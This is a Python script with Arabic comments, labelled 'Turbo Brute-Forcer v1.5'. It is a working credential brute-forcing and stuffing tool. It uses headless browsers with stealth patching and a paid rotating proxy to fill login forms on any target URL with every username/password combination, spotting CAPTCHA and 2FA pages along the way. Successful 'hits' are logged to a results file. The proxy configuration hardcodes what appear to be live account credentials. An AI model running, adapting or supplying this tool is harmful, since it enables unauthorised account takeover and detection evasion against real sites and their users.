from playwright.sync_api import sync_playwright
from playwright_stealth import Stealth
from rich import print
from rich.panel import Panel
from rich.table import Table
from rich.console import Console
import sys
import os
import time
import concurrent.futures
import random

# إعداد الكونسول للتصميم الجمالي
console = Console()

# --- [ 1. بنوك البيانات الكاملة - لا يوجد أي سطر ناقص ] ---

WAF_INDICATORS = [
'cloudflare', 'sucuri', 'incapsula', 'akamai', 'perimeterx',
'access denied', '403 forbidden', 'ddos protection', 'checking your browser',
'security check', 'wait a moment', 'verifying your browser', 'shield', 'protection'
]

USER_BANK = [
'user', 'username', 'login', 'email', 'mail', 'phone', 'uid', 'id', 'account',
'handle', 'identifier', 'login_fmt', 'المستخدم', 'البريد', 'اسم'
]

PASS_BANK = ['input=[id="Password"]', 'input[name="Password"]', 'input[type="password"]', 'input[placeholder*="pass"]',
'pass', 'password', 'pwd', 'psw', 'passwd', 'secret', 'key', 'token',
'pin', 'كلمة', 'السر', 'مرور'
]

IGNORE_BANK = ['search', 'query', 'q', 'find', 'بحث', 'filter', 'subscribe', 'newsletter']

FIELD_ATTRS = [
'id', 'name', 'data-testid', 'data-qa', 'aria-label', 'placeholder',
'title', 'autocomplete', 'class', 'type'
]

SUCCESS_INDICATORS = [
'hello', 'welcome', 'login successful', 'successfully logged in',
'dashboard', 'my account', 'sign out', 'logout', 'profile', 'home',
'panel', 'manage account', 'account overview', 'login info', 'last login',
'save your login info?', 'save info', 'enter the code', 'code sent to',
'code has been sent', 'send you a code', 'we emailed you a code',
'check your email', 'verification code', 'verify your identity',
'congratulations', 'sign off', 'jsmith', 'account summary', 'bank/main'
]

FAILURE_INDICATORS = [
"forgot password", "login failed", "try again", "not found", "is incorrect",
"invalid", "incorrect", "failed", "error", "wrong password", "wrong username",
"unsuccessful", "denied", "cannot be found", "sign in", "please check"
]

MFA_INDICATORS = [
'check your email', '2fa', 'two-factor', 'two factor', 'twofactor',
'verification code', 'otp', 'one-time', 'auth code', 'authentication code',
'verify your identity', 'enter the code'
]

CAPTCHA_INDICATORS = [
'captcha', 'i am not a robot', 'robot', 'verify you are human',
'hcaptcha', 'recaptcha', 'g-recaptcha', 'cf-turnstile', 'challenge'
]

def load_credentials():
    try:
        print("\n[bold cyan][1] Use Default Files (test_user.txt / test_pass.txt)[/bold cyan]")
        print("[bold cyan][2] Enter Custom File Paths[/bold cyan]")
        choice = input("[?] Choice: ").strip()

        if choice == '2':
            u_file = input("[?] Enter Usernames File Path: ").strip()
            p_file = input("[?] Enter Passwords File Path: ").strip()
        else:
            u_file = 'test_user.txt'
            p_file = 'test_pass.txt'

        if not os.path.exists(u_file) or not os.path.exists(p_file):
            print("[bold red][!] Error: Files not found. Check paths.[/bold red]")
            return None, None

        with open(u_file, 'r', encoding='utf-8') as f:
            usernames = [l.strip() for l in f if l.strip()]
        with open(p_file, 'r', encoding='utf-8') as f:
            passwords = [l.strip() for l in f if l.strip()]

        return usernames, passwords
    except Exception as e:
        print(f"[bold red]Error loading files: {e}[/bold red]")
        return None, None

# --- [ 2. الدوال التحليلية والمنطق البرمجي المفصل ] ---

def get_best_selector(element) -> str | None:
    for attr in FIELD_ATTRS:
        try:
            val = element.get_attribute(attr)
            if not val or val.lower() == 'none':
                continue
            if attr == 'class':
                val = val.split()[0] if val.split() else val
                return f'input[class*="{val}"]'
            return f'input[{attr}="{val}"]'
        except:
            continue
    return None

def find_login_inputs_detailed(page):
    all_visible_inputs = page.locator('input:visible').all()
    user_fields = []
    pass_fields = []

    for el in all_visible_inputs:
        try:
            i_id = str(el.get_attribute('id') or '').lower()
            i_nm = str(el.get_attribute('name') or '').lower()
            i_tp = str(el.get_attribute('type') or '').lower()
            i_pl = str(el.get_attribute('placeholder') or '').lower()
            i_lb = str(el.get_attribute('aria-label') or '').lower()

            combined_id = f"{i_id} {i_nm} {i_tp} {i_pl} {i_lb}"

            if any(term in combined_id for term in IGNORE_BANK):
                continue

            selector = get_best_selector(el)
            if not selector:
                continue

            if i_tp == 'password' or any(p in combined_id for p in PASS_BANK):
                if selector not in pass_fields:
                    pass_fields.append(selector)
            elif any(u in combined_id for u in USER_BANK):
                if selector not in user_fields:
                    user_fields.append(selector)
        except:
            continue
    return user_fields, pass_fields

def find_submit_button_detailed(page):
    # مصفوفة البحث عن الأزرار مع إعطاء الأولوية للظاهر حالياً
    selectors = [
        "button:visible",
        "input[type='submit']:visible",
        "input[type='button']:visible",
        "a.btn:visible",
        ".login-button:visible",
        "[role='button']:visible",
        "div[button]:visible",
        "input[id='email-pannel-password-input']"
    ]

    for sel in selectors:
        btns = page.locator(sel).all()
        for b in btns:
            try:
                # التحقق أن الزر ليس خلف طبقة أخرى (مهم للأوفيرلاي)
                if not b.is_enabled(): continue
                
                text = str(b.inner_text() or b.get_attribute('value') or '').lower()
                if any(w in text for w in ['login', 'sign in', 'submit', 'دخول', 'next', 'continue', 'enter', 'log in']):
                    return b
            except:
                continue
    return None

# --- [ 3. محرك التنفيذ الرئيسي ] ---

def single_attempt_robust(username, password, url, proxy_config, max_retries=3):
    for attempt in range(max_retries):
        with sync_playwright() as p:
            browser = None
            try:
                browser = p.chromium.launch(headless=True)
                context = browser.new_context(proxy=proxy_config)
                page = browser.new_page()
                Stealth().apply_stealth_sync(page)

                page.route("**/*", lambda route: route.abort() if route.request.resource_type in ["image", "media", "font"] else route.continue_())

                page.goto(url, timeout=60000, wait_until="domcontentloaded")

                page_content = (page.locator('body').inner_text() or '').lower()
                if any(c in page_content for c in CAPTCHA_INDICATORS):
                    print(f"[bold yellow][!] BOT DETECTED:[/bold yellow] {username} | URL: {page.url}")
                    with open('bot_detected.txt', 'a', encoding='utf-8') as f:
                        f.write(f'BOT_CAPTCHA: {username}:{password} | URL: {page.url}\n')
                    return

                time.sleep(1)
                u_sels, p_sels = find_login_inputs_detailed(page)
                
                if not u_sels:
                    if attempt < max_retries - 1: continue
                    return

                # إدخال المستخدم
                page.locator(u_sels[0]).fill(username)
                
                # التعامل مع الأوفيرلاي (إذا لم يظهر حقل الباسورد فوراً)
                if not p_sels:
                    btn_step1 = find_submit_button_detailed(page)
                    if btn_step1:
                        btn_step1.click(force=True)
                        # انتظار الأوفيرلاي الثاني ليفتح
                        time.sleep(1.5)
                        # إعادة مسح الصفحة بالكامل للبحث عن حقل الباسورد والزر الجديد
                        u_sels, p_sels = find_login_inputs_detailed(page)

                # إدخال الباسورد إذا وجد
                if p_sels:
                    page.locator(p_sels[0]).fill(password)

                time.sleep(0.5)

                old_url = page.url
                # البحث عن الزر النهائي (الموجود على الأوفيرلاي الحالي)
                final_btn = find_submit_button_detailed(page)
                
                if final_btn:
                    final_btn.click(force=True)
                else:
                    page.keyboard.press('Enter')

                # فحص النتائج
                try:
                    page.wait_for_function(
                        """(args) => {
                            const txt = document.body.innerText.toLowerCase();
                            const currentUrl = window.location.href.toLowerCase();
                            return currentUrl !== args.oldUrl.toLowerCase() || 
                                   args.success.some(i => txt.includes(i)) || 
                                   args.fail.some(i => txt.includes(i)) ||
                                   args.mfa.some(i => txt.includes(i));
                        }""",
                        arg={'oldUrl': old_url, 'success': SUCCESS_INDICATORS, 'fail': FAILURE_INDICATORS, 'mfa': MFA_INDICATORS},
                        timeout=15000 
                    )
                    page.wait_for_load_state("networkidle", timeout=5000)
                except:
                    time.sleep(2)

                final_body = (page.locator('body').inner_text() or '').lower()
                final_url = page.url.lower()

                if any(ind in final_body for ind in MFA_INDICATORS):
                    print(Panel(f"[bold blue]⏳ 2FA DETECTED:[/bold blue] {username}:{password}\nURL: {final_url}", border_style="blue", expand=False))
                    with open('accounts_results.txt', 'a', encoding='utf-8') as f:
                        f.write(f'2FA_REQUIRED: {username}:{password} | URL: {final_url}\n')
                    return

                is_link_changed = url.lower().rstrip('/') not in final_url
                has_success_text = any(ind in final_body for ind in SUCCESS_INDICATORS)
                has_failure_text = any(ind in final_body for ind in FAILURE_INDICATORS)

                if (is_link_changed or has_success_text) and not has_failure_text:
                    print(Panel(f"[bold green]✔ HIT![/bold green] {username}:{password}\nURL: {final_url}", border_style="green", expand=False))
                    with open('accounts_results.txt', 'a', encoding='utf-8') as f:
                        f.write(f'SUCCESS_HIT: {username}:{password} | URL: {final_url}\n')
                    return

                print(f"[red][-] Failed:[/red] {username}:{password} | URL: {final_url}")
                return

            except Exception as e:
                if attempt < max_retries - 1: continue
                print(f"[dim red][!] Error: {str(e)[:30]}[/dim red]")
            finally:
                if browser: browser.close()

def run_turbo_brute():
    console.print(Panel("[bold cyan]🚀 Turbo Brute-Forcer v1.5 (Nahmi Framework)[/bold cyan]", border_style="cyan"))
    target = input('[?] Enter URL: ').strip()
    workers_in = input("[?] Number of Workers: ")
    number_of_workers = int(workers_in) if workers_in.isdigit() else 1
    usernames, passwords = load_credentials()
    if not usernames or not passwords: return
    all_combos = [(u, p) for u in usernames for p in passwords]
    with concurrent.futures.ThreadPoolExecutor(max_workers=number_of_workers) as executor:
        futures = [executor.submit(single_attempt_robust, u, p, target, {
            "server": "http://p.webshare.io:80",
            "username": "nszlpzly-gb-1",
            "password": "df5e46w4t0gn"
        }) for u, p in all_combos]
        concurrent.futures.wait(futures)

if __name__ == "__main__":
    run_turbo_brute()